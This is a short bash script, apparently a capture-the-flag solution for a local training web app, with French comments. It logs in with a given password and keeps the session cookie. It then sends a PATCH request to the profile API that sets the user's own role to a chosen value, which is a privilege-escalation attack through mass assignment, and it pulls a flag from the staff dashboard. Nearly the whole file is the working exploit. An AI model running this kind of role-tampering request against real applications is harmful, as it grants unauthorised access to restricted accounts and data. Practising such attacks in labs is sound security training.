#!/usr/bin/env bash

EMAIL="benjamin@student.42.tech"
LINK="http://localhost:4942"

#Besoin du mdp pour faire un curl de connection et avoir le token dans le cookie
if [ "$#" -ne 2 ]; then
    echo "usage: bash script.sh <mdp> <role>" >&2
    exit 1
fi

ROLE=$2

#Connection avec le mdp
curl -i -c "cookies.txt" -X POST "$LINK/login" \
  --data-urlencode "identity=$EMAIL" \
  --data-urlencode "password=$1"

#Changement de role
curl -i -b "cookies.txt" -c "cookies.txt" -X PATCH "$LINK/api/profile" \
  -H "Content-Type: application/json" \
  --data "{\"role\":\"$ROLE\"}"

#On recupere le flag sur la page staff, maintenant accessible en cadet
echo
echo "Flag :"
curl -s -b "cookies.txt" "$LINK/staff/dashboard" | grep -oE "FLAG\{[^}]+\}"
